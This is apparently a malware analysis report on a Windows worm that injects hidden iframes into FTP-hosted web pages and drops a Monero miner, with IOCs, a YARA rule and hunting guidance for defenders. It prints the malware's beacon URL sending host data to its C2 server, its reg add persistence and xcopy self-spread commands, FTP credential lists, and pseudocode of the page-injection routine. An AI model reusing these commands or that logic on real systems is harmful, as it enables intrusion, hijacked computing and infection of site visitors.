# Malware Analysis Report

**Sample:** `02ca4397da55b3175aaa1ad2c99981e792f66151.bin`
**Family:** Win32 FTP Website Spreader + Monero (XMR) Coin Miner Dropper ("Photo.scr" campaign)
**Analyst:** Nyx
**Date:** 2026-11-30
**Classification:** Trojan-Dropper / Worm / CoinMiner (multi-stage, packed payload)

---

## 1. Executive Summary

The sample is a 32-bit Windows executable that does three things, in order:

1. **Infects writable FTP servers** it can guess credentials for, by downloading each web page, injecting a hidden `<iframe>` that loads `Photo.scr` from the same directory, then uploading the modified page back. It recurses through directories and handles 15 web-extension types.
2. **Drops and runs a Monero miner** (`NsCpuCNMiner32.exe`) extracted from its own resource section, then persists both itself and the miner via the `HKCU\...\Run` key. It also copies itself to every drive letter it can reach (USB/network share spreading).
3. **Beacons to a command-and-control server** (`hrtests.ru`) to report host telemetry and to fetch an updated miner command line. Responses are obfuscated with a fixed 49-character substitution alphabet.

Execution is finished off with a **thread storm** (400 threads per batch, unbounded counter) that re-triggers the FTP infection routine against a rotating pair of hard-coded credential lists and a hard-coded domain list.

The embedded payload is a VMProtect-packed build of a CryptoNight CPU miner (original PDB path: `E:\CryptoNight\bitmonero-master\src\miner\Release\Crypto.pdb`), mining to a hard-coded Monero wallet.

**Verdict: malicious. Do not execute. Submit the embedded payload to a sandbox only with network isolation.**

---

## 2. Sample Identity

| Property | Value |
|---|---|
| File name | `02ca4397da55b3175aaa1ad2c99981e792f66151.bin` |
| MD5 | `aba2d86ed17f587eb6d57e6c75f64f05` |
| SHA-1 | `aeccba64f4dd19033ac2226b4445faac05c88b76` |
| SHA-256 | `807126cbae47c03c99590d081b82d5761e0b9c57a92736fc8516cf41bc564a7d` |
| Size | 1,578,496 bytes (1.51 MiB) |
| Format | PE32, GUI subsystem, Intel i386 |
| Magic | `PE\0\0`, optional header `0x10B` (PE32) |
| Image base | `0x400000` |
| Entry point RVA | `0x12A0` |
| Compile timestamp | `1454793894` → **2016-02-06 21:24:54 UTC** |
| Toolchain | MinGW / **TDM-GCC 4.8.1**, winpthreads-svn6233 |
| Overlay | none |
| Packed? | Loader is not packed; embedded resource **is** (entropy 7.93) |

**Embedded payload (`RCDATA1`):**

| Property | Value |
|---|---|
| Size | 1,433,600 bytes |
| MD5 | `3afeb8e9af02a33ff71bf2f6751cae3a` |
| SHA-1 | `fd358cfe41c7aa3aa9e4cf62f832d8ae6baa8107` |
| SHA-256 | `a0eba3fda0d7b22a5d694105ec700df7c7012ddc4ae611c3071ef858e2c69f08` |
| Format | PE32, console subsystem, i386 |
| Compile timestamp | `1406117385` → **2014-07-23 12:09:45 UTC** |
| Sections | `.text .rdata .data .tls .vmp0 .vmp1 .reloc .rsrc` |
| Packer | **VMProtect** (`.vmp0` / `.vmp1`, EP placed at `0x24F455` inside `.vmp1`, `.text`/`.rdata`/`.data` raw sizes = 0) |
| PDB artifact | `E:\CryptoNight\bitmonero-master\src\miner\Release\Crypto.pdb` |
| Dropped as | `%TEMP%\NsCpuCNMiner32.exe` |

Note the seven-year gap between payload build (2014) and loader build (2016): the loader is a custom wrapper around a repurposed open-source CryptoNight miner.

---

## 3. Structural Analysis

### 3.1 Sections (loader)

| Name | VA | VSize | Raw | Entropy | Note |
|---|---|---|---|---|---|
| `.text` | `0x1000` | `0x137D0` | `0x13800` | 6.10 | loader code + all campaign logic |
| `.data` | `0x15000` | `0x464` | `0x600` | 2.15 | credential / domain / extension tables |
| `.rdata` | `0x16000` | `0x2814` | `0x2A00` | 5.21 | format strings, C2 URL |
| `.eh_frame` | `0x19000` | `0x3F8` | `0x400` | 4.60 | GCC exception frames |
| `.bss` | `0x1A000` | `0x4B4C` | 0 | 0 | uninitialised globals |
| `.idata` | `0x1F000` | `0xD98` | `0xE00` | 5.21 | 5 DLLs, 117 imports |
| `.CRT` | `0x20000` | `0x1C` | `0x200` | 0.17 | |
| `.tls` | `0x21000` | `0x20` | `0x200` | 0.21 | TLS callbacks (present, benign) |
| `.rsrc` | `0x22000` | `0x169230` | `0x169400` | **7.92** | icons + **embedded miner PE** |

`.rsrc` is 91% of the file and holds `RCData/1033` = `RCDATA1` (1.43 MB, MZ header, entropy 7.93).

### 3.2 Imports (the whole capability set is right here)

| DLL | Notable APIs |
|---|---|
| `WININET.DLL` | `InternetOpenA`, `InternetConnectA`, `InternetOpenUrlA`, `InternetReadFile`, `InternetSetOptionA`, `FtpFindFirstFileA`, `InternetFindNextFileA`, `FtpGetFileA`, `FtpPutFileA`, `FtpOpenFileA`, `InternetCloseHandle` |
| `KERNEL32.dll` | `FindResourceA`, `LoadResource`, `LockResource`, `SizeofResource`, `CreateFileA`, `WriteFile`, `DeleteFileA`, `ExpandEnvironmentStringsA`, `GetModuleFileNameA`, `ShellExecuteA` (via shell32), `CreateMutexA`, `AddAtomA`/`FindAtomA`/`GetAtomNameA`, `SetUnhandledExceptionFilter`, `QueryPerformanceCounter`, `GetTickCount`, `Sleep`, `VirtualProtect`, `ExitProcess` |
| `SHELL32.DLL` | `ShellExecuteA` (command execution vehicle) |
| `msvcrt.dll` | CRT: `fopen`, `fscanf`, `fwrite`, `sprintf`, `strstr`, `strcpy`, `strncpy`, `rand`, `srand`, `_beginthread` |

**`WININET` + FTP triad (`FtpGetFileA`/`FtpPutFileA`/`FtpFindFirstFileA`) + `SHELL32!ShellExecuteA` + `FindResourceA/LoadResource` is the signature.** No `advapi32` (registry writes go through `reg.exe`), no `WSA*` sockets, no crypto APIs — everything network-side is `wininet`, everything process-side is `cmd.exe`.

`IMPHASH`: `87e83bda436138fd7844ecd76decc70d` (117 functions)

### 3.3 Anti-analysis / evasion observed

- `SetUnhandledExceptionFilter` with a SEH handler at `0x401110` that classifies `STATUS_*` codes (`0xC0000005`, `0xC000001D`, `0xC0000091`–`0xC0000096`) and silently continues. This is GCC's standard emulation of MSVC SEH rather than a true anti-debug trap, but it does swallow crashes so the loader keeps running.
- RNG seeded from `QueryPerformanceCounter` × `GetTickCount` (see `0x401c34`–`0x401c52`), plus `Sleep(GetTickCount() & 0xFF)` before each beacon — timing jitter, mild sandbox-slowing.
- No `IsDebuggerPresent`, no `NtQueryInformationProcess`, no `cpuid` hypervisor checks in the loader (the CPUID block at `0x40c350` is GCC CPU-feature detection, not VM detection).
- All process execution is routed through `cmd.exe` via `ShellExecuteA`, so the malware has no direct `CreateProcess` import — cheap static evasion.
- Registry persistence is written by the `reg.exe` command line embedded in the strings, not `RegSetValueEx`.

---

## 4. Capability Map

| # | Capability | Implementation | Evidence |
|---|---|---|---|
| 1 | FTP credential brute / reuse | 2 hard-coded credential arrays, random selection per thread | `0x4150A0`, `0x415120` tables; `0x401C8B`, `0x401CA0` |
| 2 | FTP directory recursion | `%s/%s` path join, recursive call | `0x401A4A`, `0x401AB9` |
| 3 | HTML injection (iframe) | `fscanf "%80s"` scan, `strstr "Photo.scr"` guard, `fwrite` 65-byte block | `0x416050`, `0x4017F6`–`0x401869` |
| 4 | Web-form credential harvesting | same routine checks `.php/.asp/.htm...` and upload | `0x415000` table |
| 5 | Miner drop | `FindResourceA/LoadResource/LockResource/SizeofResource` → `CreateFileA`+`WriteFile` | `0x402289`–`0x4023A1` |
| 6 | Miner execution | `cmd /c start /b %TEMP%\NsCpuCNMiner32.exe -dbg -1 <args>` | `0x416214`, `0x40224C` |
| 7 | Persistence | `reg add HKCU\...\Run /v "Run"` | `0x416338`, `0x402483` |
| 8 | Removable / network share spread | `xcopy /y <self> <drive>:\` over A–Z minus some letters | `0x416398`, `0x402509` |
| 9 | Thread storm | `_beginthread` × 400 per batch, counter → 96,000,000 | `0x402552`–`0x4025B1` |
| 10 | C2 telemetry beacon | `http://hrtests.ru/S.php?ver=24&...` | `0x416094`, `0x4019BC` |
| 11 | Second-stage config beacon + decoding | `http://<ip>/test.html?<n>` ×900, 49-char substitution | `0x416140`, `0x401F44`, `0x402110` |
| 12 | Miner pool/wallet update | parses `"Section"`, `"-o"`, `"-p x"` from decoded C2 body | `0x402189`–`0x40222E` |
| 13 | Payload execution from FTP download | `FtpOpenFileA` → `%APPDATA%` path | `0x40193A` |
| 14 | Sandbox noise | `ShellExecuteA` "cmd" "open" for every action, `Sleep(10000)` between batches | `0x4026A0` |

---

## 5. Execution Workflow

This is the runtime chain, in order, with the addresses that prove it.
Full diagrams of this flow are in [`workflow.md`](workflow.md):

- **End-to-end chain** — entry to telemetry, including both C2 branches
- **Beacon and command channel** — the 900-request loop as a sequence diagram
- **FTP infection recursive walk** — the directory traversal and injection decision tree
- **Stage address map** — every code routine mapped to the data table it reads
- **Embedded payload** — resource to VMProtect miner

```mermaid
flowchart LR
    A[Beacon] --> B[Deobfuscate] --> C[Parse args] --> D[Drop miner]
    D --> E[Persist] --> F[Spread drives] --> G[Thread storm]
    G --> H[FTP infect] -.-> A
    H --> I[Telemetry]
```

### Stage 0 — Entry and CRT init
`0x401000` → mingw CRT startup → `__set_app_type`, `_setjmp`, thread-local setup → `0x414590` (`mainCRTStartup`) → calls `0x401E40` (application `main`, a `__main`-style wrapper) with `argc/argv`.

`0x401E40` sets up the two campaign state blocks (credential arrays at `0x415380` + `0x4150A0`), zeroes a 0xF9FC-byte buffer with `memset`, then falls into the beacon loop at `0x401ED1`.

### Stage 1 — Beacon loop (`0x401ED1` → `0x402070`)
1. `Sleep(0x7D0)` = **2000 ms**.
2. `InternetOpenA(NULL, INTERNET_OPEN_TYPE_PRECONFIG, 0, 0, 0)`.
3. Loop index `i` from 0 to `0x384` (**900 iterations**):
   - `sprintf("%s%u", "http://<host>/test.html?", i)` style URL built from the IP/`%d.%d.%d.%d` template at `0x416134`.
   - `InternetOpenUrlA(hInternet, url, 0, 0, 0, 0)`.
   - `InternetReadFile` into a 0xFA00-byte buffer (64,000 bytes).
   - Reject if body `<= 0x800` bytes (`0x40200D`).
   - `strstr(body, "Sr&w09.")` (`0x416157`) must hit, and `strlen` of the tail must be `<= 0x400` — i.e. the C2 validates its own response with an 8-byte magic token.
   - `InternetCloseHandle`; on 900 misses → `ExitProcess`-adjacent path out of the loop.

`"Sr&w09."` is the beacon handshake constant. Its presence in a PCAP body is a high-confidence IOC.

### Stage 2 — Response deobfuscation (`0x40207C` → `0x402139`)
A 49-byte substitution alphabet is assembled on the stack:
```
[,.:?&%=@!1234567890/qwertyuiopasdfghjklzxcvbnm␠
```
For each byte of the response, the loader finds its index in the alphabet and replaces it with `alphabet[0x2F - index]` (`0x402128`–`0x402134`). That is a fixed **ROT-47-style reflection over a custom alphabet** — deterministic, so any captured C2 response is trivially reversible with the same table.

### Stage 3 — Second-stage command parsing (`0x402147` → `0x4025D1`)
- `GetTickCount`, `sprintf("%s%d", "pool", tick)` → builds a session/pool tag.
- `strstr(body, "Section")`: if absent, jump to `0x4025D1`, which **copies the 0x25-dword miner template** (`0x41617C`, 151 bytes) into a stack buffer and jumps back into the drop routine. So the default hard-coded pool/wallet is used.
- If present: `strcpy` the section, then `strstr(body, "-o")` and `strstr(body, "-p x")`, and `strncpy` the slice between them into the miner argument buffer (`0x41617C`). **This is how the operator swaps pool or wallet per-victim.**
- The resulting command line is wrapped as:
  ```
  -o stratum+tcp://mine.moneropool.com:3336 -t 1 -u 42n7TT... -p x
  ```
  (default, when C2 is silent)

### Stage 4 — Miner extraction and launch (`0x402246` → `0x402445`)
1. `strncpy` the args, `sprintf("/c start /b %%TEMP%%\\NsCpuCNMiner32.exe -dbg -1 %s", args)`.
2. `ExpandEnvironmentStringsA("%TEMP%")` → real temp path.
3. `FindResourceA(NULL, "RCDATA1", RT_RCDATA=10)` → `LoadResource` → `LockResource` → `SizeofResource`.
4. `sprintf("%s\\NsCpuCNMiner32.exe", tempdir)`; `CreateFileA(path, GENERIC_WRITE=0x40000000, 0, 0, CREATE_ALWAYS=2, 0, 0)`.
5. `WriteFile` the full 1,433,600 bytes; `CloseHandle`.
6. If bytes written: `ShellExecuteA(NULL, "open", "cmd", "/c start /b ...", 0, 0)` → **miner runs detached, no window**.
7. `ShellExecuteA(NULL, "open", "cmd", "/c (echo stratum+tcp://mine.moneropool.com:3333& echo ...crypto-pool.fr:3333& echo ...prohash.net:7777& echo ...minexmr.com:5555)> %TEMP%\pools.txt", 0, 0)` → writes a **fallback pool list** for the miner.

### Stage 5 — Persistence (`0x402448` → `0x4024D3`)
1. `GetModuleFileNameA(NULL, buf, 0x800)` → own path.
2. `sprintf("/c reg add \"HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\" /v \"Run\" /d \"%s\" /t REG_SZ /f", selfpath)`.
3. `ShellExecuteA(NULL, "open", "cmd", that, 0, 0)`.

Value name is literally **`Run`** under the user's Run key — generic enough to blend in.

### Stage 6 — Drive spread (`0x4024D3` → `0x40254F`)
1. `Sleep(10000)` (10 s) — lets the miner settle.
2. `sprintf("/c for %%i in (A B C D E F G H J K L M N O P R S T Q U Y I X V X W Z) do xcopy /y \"%s\" %%i:\\", selfpath)`.
3. `ShellExecuteA` → copies itself to the **root of every drive letter** in that list (all letters except none — the list is 27 entries and deliberately jumbled, which is itself a fingerprint).
4. Sets loop counter `0x190` = **400**.

### Stage 7 — Thread storm (`0x402560` → `0x4025B1`)
- Inner loop 400×: `Sleep(1)`, `_beginthread(0x401B60, 0, counter)`.
- Outer loop: `++counter` until `0x5B8D800` = **96,000,000**, `Sleep(10000)` between batches.

Effective behaviour: ~400 live threads are created every 10 seconds, up to 96 million thread creations — a resource-exhaustion and connection flood against whatever the worker threads target.

### Stage 8 — Worker thread (`0x401B60`)
Each thread:
1. `QueryPerformanceFrequency` + `QueryPerformanceCounter` + `GetTickCount`, `Sleep(tick & 0xFF)`.
2. Seed `srand((QPC delta × 1,000,000) / freq ^ tick)`, fill a 12-int random array, then **draw random indices**:
   - username from table `0x4150A0` (25 slots: `ftp`, `anonymous`, `Admin`, `admin`, `www-data`, …)
   - password from table `0x415120` (30 slots: `ftp`, `anonymous`, `administrator`, `test`, `password`, `pass`, `pass1234`, `123`, `1234`…`1234567890`, `qwerty`, `devry`, `000000`, `111111`, `123123`, `abc123`, `admin123`, `derok010101`, `windows`, `123qwe`)
   - host from table `0x415380`: `stafftest.ru`, `hrtests.ru`, `profetest.ru`, `testpsy.ru`, `pstests.ru`, `qptest.ru`, `prtests.ru`, `jobtests.ru`, `iqtesti.ru`
3. `strcpy` the chosen pair, then call `0x401340` with (host, user, pass, path, recurse-flag).

That is not a DGA; it is a **static target list of 9 look-alike test/psychology domains**. The randomisation only shuffles order.

### Stage 9 — FTP infection routine (`0x401340`, recursive)
```
InternetOpenA(NULL, PRECONFIG, 0, 0, 0)                       // wininet session
InternetConnectA(hI, host, 21, user, pass,
                 INTERNET_SERVICE_FTP, INTERNET_FLAG_PASSIVE, 0)
FtpFindFirstFileA(hFtp, path, &WIN32_FIND_DATA, INTERNET_FLAG_NO_CACHE_WRITE, 0)
  loop InternetFindNextFileA:
    if (attrs & FILE_ATTRIBUTE_DIRECTORY):
        if name != "." && name != "..":
            sprintf("%s/%s", path, name);   recurse 0x401340
    else:
        for each of 15 extensions:
            if strstr(name, ext):  →  FtpGetFileA(hFtp, path, "%TEMP%\<name>", ...)
                                      fopen(local, "r+")
                                      while fscanf(fp, "%80s", line) == 1:
                                          if strstr(line, "Photo.scr") → infected = 1
                                      if !infected:
                                          fwrite("\n<iframe src=Photo.scr width=1 "
                                                 "height=1 frameborder=0>\n</iframe>\n",
                                                 1, 65, fp)          // 0x416050
                                      fclose
                                      FtpPutFileA(hFtp, local, remote, ...)  // upload back
                                      DeleteFileA(local)
```

Extension list (`0x415000`, 15 entries, each NUL-padded):
`.php .PHP .htm .HTM .xml .XML .dhtm .DHTM .phtm .xht .htx .mht .bml .asp .shtm`

The injected snippet is **65 bytes**, always the same, and the guard is the literal string `Photo.scr` — so re-infection is idempotent.

`FtpOpenFileA` at `0x40193A` (`GENERIC_WRITE` + binary transfer) is the alternate write path used when the file could not be pulled locally.

### Stage 10 — Telemetry beacon (`0x401905`)
When the recursion flag is `0`, the routine instead reports home:
```
ExpandEnvironmentStringsA("%APPDATA%") → startup path
sprintf("http://hrtests.ru/S.php?ver=24&pc=%s&user=%s&sys=%s&cmd=%s&startup=%s/%s",
        hostname, username, osver, cmdline, %APPDATA%, localpath)
InternetOpenUrlA(...); InternetReadFile(...)
```
`ver=24` is the build/version tag — useful for clustering campaigns.

---

## 6. Indicators of Compromise

### Network
| Type | Value |
|---|---|
| C2 URL | `http://hrtests.ru/S.php?ver=24&pc=<host>&user=<user>&sys=<os>&cmd=<cmdline>&startup=<appdata>/<path>` |
| Beacon host | `hrtests.ru` |
| Beacon handshake token | `Sr&w09.` |
| Beacon path | `/test.html?<integer>` (0–899) |
| FTP brute targets | `stafftest.ru`, `hrtests.ru`, `profetest.ru`, `testpsy.ru`, `pstests.ru`, `qptest.ru`, `prtests.ru`, `jobtests.ru`, `iqtesti.ru` |
| Mining pool | `stratum+tcp://mine.moneropool.com:3336` (also `:3333`) |
| Mining pool | `stratum+tcp://monero.crypto-pool.fr:3333` |
| Mining pool | `stratum+tcp://xmr.prohash.net:7777` |
| Mining pool | `stratum+tcp://pool.minexmr.com:5555` |
| XMR wallet | `42n7TTpcpLe8yPPLxgh27xXSBWJnVu9bW8t7GuZXGWt74vryjew2D5EjSSvHBmxNhx8RezfYjv3J7W63bWS8fEgg6tct3yZ` |
| Beacon marker | request bodies > 0x800 bytes containing `Sr&w09.` |

### Host
| Type | Value |
|---|---|
| Dropped PE | `%TEMP%\NsCpuCNMiner32.exe` (SHA-256 `a0eba3fd…c69f08`) |
| Dropped text | `%TEMP%\pools.txt` |
| Temp artifacts | `%TEMP%\<downloaded web file>` (deleted after re-upload) |
| Registry | `HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run` → value name **`Run`**, data = path to the loader |
| Injected file content | `\n<iframe src=Photo.scr width=1 height=1 frameborder=0>\n</iframe>\n` |
| Self-copy | `<X>:\` root of every letter A–Z |

### Static
| Type | Value |
|---|---|
| SHA-256 | `807126cbae47c03c99590d081b82d5761e0b9c57a92736fc8516cf41bc564a7d` |
| MD5 | `aba2d86ed17f587eb6d57e6c75f64f05` |
| IMPHASH | `87e83bda436138fd7844ecd76decc70d` |
| Resource | `RCData #1` named `RCDATA1`, 1,433,600 bytes, `MZ` header |
| PDB string | `E:\CryptoNight\bitmonero-master\src\miner\Release\Crypto.pdb` |
| Compiler string | `GCC: (tdm-2) 4.8.1`, `c:/crossdev/src/winpthreads-svn6233/src/mutex.c` |

---

## 7. YARA Rule

```yara
rule Win32_PhotoScr_FTP_Spreader_XMRDropper
{
    meta:
        author      = "Nyx"
        description   = "FTP website iframe injector dropping VMProtect'd CryptoNight miner"
        date        = "2026-11-30"
        sha256      = "807126cbae47c03c99590d081b82d5761e0b9c57a92736fc8516cf41bc564a7d"

    strings:
        $c2      = "http://hrtests.ru/S.php?ver=24&pc=%s&user=%s&sys=%s&cmd=%s&startup=%s/%s" ascii
        $hs      = "Sr&w09." ascii
        $ifr     = "<iframe src=Photo.scr width=1 height=1 frameborder=0>" ascii
        $miner   = "NsCpuCNMiner32.exe" ascii
        $pool    = "stratum+tcp://mine.moneropool.com:3336" ascii
        $wallet  = "42n7TTpcpLe8yPPLxgh27xXSBWJnVu9bW8t7GuZXGWt74vryjew2D5EjSSvHBmxNhx8RezfYjv3J7W63bWS8fEgg6tct3yZ" ascii
        $run     = "HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run" ascii
        $xcopy   = "xcopy /y \"%s\" %%i:\\" ascii
        $exts    = ".dhtm" ascii
        $exts2   = ".shtm" ascii
        $alpha   = "[,.:?&%=@!1234567890/qwertyuiopasdfghjklzxcvbnm" ascii
        $ftpapi  = "FtpPutFileA" ascii
        $pdbs    = "bitmonero-master\\src\\miner\\Release\\Crypto.pdb" ascii

    condition:
        uint16(0) == 0x5A4D and filesize < 4MB and
        (
            (5 of ($c2, $hs, $ifr, $miner, $pool, $wallet, $run, $xcopy, $alpha))
            or ($pdbs and $miner)
        )
}
```

---

## 8. Detection & Hunting Guidance

**Process / command line**
- `cmd.exe /c start /b %TEMP%\NsCpuCNMiner32.exe -dbg -1 ...`
- `cmd.exe /c reg add "HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /v "Run" ...`
- `cmd.exe /c for %i in (A B C ... Z) do xcopy /y "..." %i:\`
- `cmd.exe /c (echo stratum+tcp://... )> %TEMP%\pools.txt`
- High count of `_beginthread`-spawned processes hitting port 21 outbound.

**Network**
- FTP (21/TCP) sessions from a workstation to many distinct hosts in a short window, especially to `*.ru` test/psychology domains.
- HTTP GETs to `/test.html?<number>` sequences 0→899 at ~2 s intervals, with response bodies > 2 KB.
- `*.minexmr.com`, `*.moneropool.com`, `*.crypto-pool.fr`, `*.prohash.net` on 3333/3336/5555/7777.

**File system**
- Any `%TEMP%\NsCpuCNMiner32.exe` (1.4 MB, VMProtect sections `.vmp0`/`.vmp1`).
- Web roots containing `Photo.scr` and pages ending with the 65-byte iframe block.
- Executable copies at the root of removable drives.

**Registry**
- Non-standard `Run` value literally named `Run` under HKCU pointing to a user-writable directory.

---

## 9. Analyst Notes / Open Questions

- **Wallet reuse:** the same XMR address appears in both the default command line and the pool list, which means the C2 parser at `0x402147` is only needed for rotating pool/algorithm — not for changing the payout address. That argues the operator is the same as (or a reseller of) the 2014 CryptoNight campaign.
- **Two credential tables, one target list:** the loader has 25 username slots and 30 password slots but only 9 hosts. This is a "fire and forget" web-defacement worm: it will burn through credentials against a fixed set of compromised servers rather than hunting broadly.
- **`ver=24`** in the beacon suggests this is the 24th build of one person's loader; older versions likely exist with different tokens. Pivoting on `S.php?ver=` across telemetry is the cheapest way to find siblings.
- **`Photo.scr`** is dropped by the *server-side* half of the campaign (the infected page serves a screensaver the visitor downloads), so the `.scr` itself is a separate payload not present in this sample.
- The payload's `.text`/`.rdata`/`.data` raw sizes are zero, so **static analysis of the miner requires unpacking `.vmp1` at `0x24F455`**. For behavioural confirmation: run the extracted `RCDATA1` in a Windows VM with a fake stratum server and watch for `stratum` handshake + CryptoNight memory-hard init (>2 MB scratchpad allocation).
- Loader is **not** packed and has no anti-VM, so emulation or a standard sandbox will reach the drop stage cleanly. Run it with egress fully controlled.
